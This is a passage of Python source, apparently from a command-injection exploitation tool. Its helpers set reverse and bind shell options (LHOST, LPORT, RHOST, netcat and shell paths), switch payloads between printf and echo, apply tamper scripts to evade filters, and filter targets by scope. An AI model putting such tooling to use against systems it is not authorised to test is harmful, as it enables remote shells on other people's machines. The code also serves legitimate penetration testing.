      message = "Please specify the full path to the Python interpreter executable (e.g. '" + settings.WIN_CUSTOM_PYTHON_INTERPRETER  + "') "
      custom_interpreter = common.read_input(message, default=settings.WIN_CUSTOM_PYTHON_INTERPRETER, check_batch=True)
      # A blank answer keeps the interpreter already in use, which the payloads concatenate as a string.
      if custom_interpreter and custom_interpreter.strip():
        settings.WIN_PYTHON_INTERPRETER = custom_interpreter.strip()
      settings.USER_DEFINED_PYTHON_DIR = True
      break
    else:
      common.invalid_option(python_dir)
      pass

"""
Check if to use '/bin' standard subdirectory
"""
"""
A random path under '/tmp' - a fixed name would clash between concurrent sessions and is trivially predictable.
"""
def random_tmp_path(length=5):
  return "/tmp/" + ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(length))

# Ask once whether the target keeps its shell binaries under '/bin/'.
def use_bin_subdir(nc_alternative, shell):
  # Asked once per run - every "run" re-asking the same question is just noise.
  while settings.USE_BIN_SUBDIR_CHOICE is None:
    message = "Use '/bin/' as the path prefix for shell and netcat? [y/N] "
    enable_bin_subdir = common.read_input(message, default="N", check_batch=True)
    if enable_bin_subdir in settings.CHOICE_YES :
      settings.USE_BIN_SUBDIR_CHOICE = True
    elif enable_bin_subdir in settings.CHOICE_NO:
      settings.USE_BIN_SUBDIR_CHOICE = False
    elif enable_bin_subdir in settings.CHOICE_QUIT:
      raise SystemExit()
    else:
      common.invalid_option(enable_bin_subdir)
      pass

  if settings.USE_BIN_SUBDIR_CHOICE:
    return "/bin/" + nc_alternative, "/bin/" + shell
  return nc_alternative, shell

"""
Set up the Python interpreter on linux target host.
"""
def set_python_interpreter():
  while True:
    message = "Do you want to use '" + settings.LINUX_PYTHON_INTERPRETER
    message += "' as default Python interpreter on the target host? [Y/n] "
    python_interpreter = common.read_input(message, default="Y", check_batch=True)
    if python_interpreter in settings.CHOICE_YES:
      break
    elif python_interpreter in settings.CHOICE_NO:
      message = "Please specify the full filesystem path of a custom Python interpreter to use (e.g. '" + settings.LINUX_CUSTOM_PYTHON_INTERPRETER + "') "
      settings.LINUX_PYTHON_INTERPRETER = common.read_input(message, default=settings.LINUX_CUSTOM_PYTHON_INTERPRETER, check_batch=True)
      settings.USER_DEFINED_PYTHON_INTERPRETER = True
      break
    else:
      common.invalid_option(python_interpreter)
      pass

"""
Every bind/reverse shell payload template hardcodes IPv4 (socket.AF_INET, no bracket syntax), so an IPv6 literal would silently generate a broken payload - reject it instead.
"""
def _is_ipv6(value):
  try:
    socket.inet_pton(socket.AF_INET6, value)
    return True
  except (OSError, socket.error):
    return False

"""
Hostnames are allowed, shell metacharacters are not.
"""
def _validate_host_or_path(option_name, value):
  if re.match(r'^[A-Za-z0-9.\-:_/]+$', value) is None:
    err_msg = "The provided " + option_name + " value contains characters that are not allowed (only letters, digits, '.', '-', ':', '_', '/')."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return False
  if value.isdigit():
    err_msg = "'" + value + "' looks like a port number, not a valid " + option_name + " host/IP - did you mean to use 'set lport'?"
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return False
  if _is_ipv6(value):
    err_msg = "IPv6 addresses are not currently supported for '" + option_name + "' - use an IPv4 address or hostname."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return False
  return True

"""
check / set rhost option for bind TCP connection
"""
def check_rhost(rhost):
  if not _validate_host_or_path("RHOST", rhost):
    return False

  settings.RHOST = rhost
  settings.print_data_to_stdout("RHOST => " + settings.RHOST)
  return True

"""
check / set lhost option for reverse TCP connection
"""
def check_lhost(lhost):

  if not _validate_host_or_path("LHOST", lhost):
    return False

  settings.LHOST = lhost
  settings.print_data_to_stdout("LHOST => " + settings.LHOST)
  return True

"""
Validate a port is a plain base-10 integer within the valid TCP port range (1-65535) - float() alone would silently accept 'nan'/'inf'/negatives/decimals/out-of-range values as a usable port.
"""
def _validate_port(port):
  if re.match(r'^\d+$', port) is None or not (1 <= int(port) <= 65535):
    err_msg = "The provided port must be numeric and in the 1-65535 range (i.e. 1234)."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return False
  return True

"""
check / set lport option for reverse TCP connection
"""
def check_lport(lport):
  if not _validate_port(lport):
    return False
  settings.LPORT = lport
  settings.print_data_to_stdout("LPORT => " + settings.LPORT)
  return True

"""
check / set srvport option for reverse TCP connection
"""
def check_srvport(srvport):
  if not _validate_port(srvport):
    return False
  settings.SRVPORT = srvport
  settings.print_data_to_stdout("SRVPORT => " + settings.SRVPORT)
  return True

"""
check / set uripath option for reverse TCP connection
"""
def check_uripath(uripath):
  settings.URIPATH = uripath
  settings.print_data_to_stdout("URIPATH => " + settings.URIPATH)
  return True

"""
check / set handler option - catch the shell with a built-in listener instead of an external nc/ncat.
"""
def check_handler(value):
  value = value.strip().lower()
  if value in settings.CHOICE_YES or value in ("on", "1", "true"):
    settings.HANDLER = True
  elif value in settings.CHOICE_NO or value in ("off", "0", "false"):
    settings.HANDLER = False
  else:
    err_msg = "The 'HANDLER' option accepts on/off (or yes/no, true/false)."
    settings.print_data_to_stdout(settings.print_error_msg(err_msg))
    return False
  settings.print_data_to_stdout("HANDLER => " + ("on" if settings.HANDLER else "off"))
  return True

"""
True when a target is within the scope given via the '--scope' option.
"""
def in_scope(url):
  if not menu.options.scope or not url:
    return True
  if re.search(menu.options.scope, url, re.I):
    return True
  # A target can be met more than once (crawling, redirections), so count it just the once.
  already_skipped = url in settings.SKIPPED_OUT_OF_SCOPE
  settings.SKIPPED_OUT_OF_SCOPE.add(url)
  if not already_skipped and settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Skipping out of scope target '" + url + "'."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  return False

"""
The command a payload prints a command's output with.

'printf' prints its arguments as they are, where 'echo' reads backslashes as escapes on some shells
and a leading '-n' as an option on all of them. Each payload uses only one of the two, and the
tamper script that trades 'printf' for 'echo' sets PRINT_WITH_ECHO for these to write 'echo'.
"""
# Several words, one space to each - the joining 'echo' does, in a format picked once per run.
# 'with_echo' names the printing for this one call, where the caller is writing both deliberately
# rather than printing the way the run prints; left out, the run's own choice stands.
def print_words(words, with_echo=None):
  if settings.PRINT_WITH_ECHO if with_echo is None else with_echo:
    return "echo " + words
  return "printf " + settings.RANDOM_PRINTF_FORMAT + " " + words

# One argument, printed as it is - with no line break behind it in either form, so both write the same.
def print_value(value):
  if settings.PRINT_WITH_ECHO:
    return "echo -n " + value
  return "printf %s " + value

# Whether the escape that prints the space reached the page as it was written, or without its backslash, beside the markers.
def printed_escape_left(page, marked):
  """
  >>> [printed_escape_left(_, "TAG7TAGTAG") for _ in ("\\\\40TAG7TAGTAG", "040TAG7TAGTAG", "TAG7TAGTAG40 ", " TAG7TAGTAG 40")]
  [True, True, True, False]
  """
  marked = re.escape(marked)
  return re.search(r"0?40" + marked + r"|" + marked + r"\\*0?40", page) is not None

"""
Print with 'echo' where the target keeps the space of a 'printf' from being one. Not where the scripts in use
are the user's own, nor where 'echo' is what the target was seen to refuse.
"""
def adopt_echo_printer():
  if settings.USER_APPLIED_TAMPER or menu.options.tamper or settings.PRINT_WITH_ECHO or settings.PRINTER_ANSWERED == "printf" or \
     tamper_dep_eval_incompatible(settings.PRINTF_TO_ECHO_TAMPER) or tamper_dep_unix_only(settings.PRINTF_TO_ECHO_TAMPER):
    return False
  settings.AUTO_TAMPER.append(settings.PRINTF_TO_ECHO_TAMPER)
  tamper_scripts(stored_tamper_scripts=False)
  return settings.PRINT_WITH_ECHO

"""
The strings of a JSON answer that hold these markers, read as the application that receives it reads them.
None where the page is not JSON, or where no string of it holds them.
"""
def json_strings_holding(page, marked):
  """
  >>> json_strings_holding('{"a": ["TT\\\\/usr\\\\u0041TT"]}', "TT")
  'TT/usrATT'
  >>> json_strings_holding("<p>TT</p>", "TT") is None
  True
  """
  found, left = [], []
  try:
    # As pairs, so of two members with the same name neither is dropped.
    left.append(json.loads(page, object_pairs_hook=lambda pairs: [list(pair) for pair in pairs]))
    while left:
      value = left.pop()
      if isinstance(value, list):
        left.extend(reversed(value))
      elif isinstance(value, str) and marked in value:
        value.encode(settings.DEFAULT_CODEC)
        found.append(value)
  except (ValueError, RecursionError):
    return None
  return settings.END_LINE.LF.join(found) or None

# A marker, a word of letters only.
def print_marker(word):
  if settings.PRINT_WITH_ECHO:
    return "echo " + word
  return "printf " + word

"""
Note which of the two printings the heuristic test came back with, where it came back with one of
them only.

Both went out in the one request, so an answer carrying one and not the other is the target's own
word on which it still lets through - suggestive rather than settled, since each went behind its
own separator and a separator the target does not take answers the same as a name it refuses. Read
as what is worth trying next, which is what the pass that reaches for the tamper script asks.
"""
def note_printer_that_answered(page):
  patterns = settings.BASIC_COMMAND_INJECTION_RESULTS
  if not patterns or not page:
    return
  answered = [name for name in ("echo", "printf") if patterns.get(name) and re.search(patterns[name], page)]
  settings.PRINTER_ANSWERED = answered[0] if len(answered) == 1 else None

"""
Whether there is an exact reading of the output to ask for on this target at all.

Only the classic payload against a Unix-like shell has one: a Windows target is read through
'for /f', which hands the output back line by line whatever is asked, and the payload built for an
alternative interpreter marks its own line breaks and has no plainer form to be told apart from. A
substitution that cannot hold another one cannot hold the 'awk' call either, and a tamper script
has the exact reading taken out of the payload altogether - the quoting it asks for is a level
deeper than the scripts take apart.

Asked of the same conditions the payload is built under, so that a question is never put to the
user where answering yes would send the very payload that was sent already.
"""
def exact_output_exists():
  return (settings.TARGET_OS != settings.OS.WINDOWS and not menu.options.interpreter
          and substitution_nests() and not any(settings.TAMPER_SCRIPTS.values()))

"""
Settle, before the first command the user asked for, how this target's command output is read - once,
so that every command after it runs a single time, in the one form.

The plain reading hands the output back as the shell's own word splitting leaves it: every run of
whitespace a single space, and the line breaks gone with them. The exact reading hands it back as
it was printed, at the cost of a payload several times the length spelling out 'awk', 'LC_ALL',
'BEGIN', 'gsub' and 'ARGV' - every one a word a filter in front of the target can be watching for.
So it is the user's to ask for, and asked before anything runs: told over an output already read,
the only way to read that output exactly is to run the command again, and a command with an effect
of its own - an append, a deletion - would have it twice.

The target is asked first whether it has 'awk' at all, by name and without running it. Where it
does not, there is no exact reading to offer and nothing is asked. Under '--batch' the answer is the
plain reading, so neither the question nor the check that would come before it is sent - unless
'--answers' names this question with a yes, which is the user asking for it in advance.
"""
def decide_exact_output(technique, read):
  if (technique != settings.INJECTION_TECHNIQUE.RESULTS_BASED or settings.EXACT_OUTPUT_CHOICE is not None
      or not settings.EXPLOITATION_STARTED or not exact_output_exists()):
    return
  settings.EXACT_OUTPUT_CHOICE = False
  message = "Do you want to preserve whitespace in command output? (more complex payloads) [y/N] "
  # Under '--batch' only an answer given by name for this question is reason to send anything.
  if menu.options.batch and str(common.predefined_answer(message) or "").lower() != "y":
    return
  if settings.VERBOSITY_LEVEL != 0:
    debug_msg = "Checking whether the target has 'awk', which reading command output exactly needs."
    settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
  if not (read(settings.AWK_PRESENCE_CHECK) or "").strip():
    if settings.VERBOSITY_LEVEL != 0:
      debug_msg = "The target has no 'awk', so command output is read the plain way."
      settings.print_data_to_stdout(settings.print_debug_msg(debug_msg))
    return
  answer = common.read_input(message, default="N", check_batch=True)
  settings.EXACT_OUTPUT_CHOICE = str(answer).lower() == "y"
  settings.RESULTS_BASED_EXACT_OUTPUT = settings.EXACT_OUTPUT_CHOICE

# eof
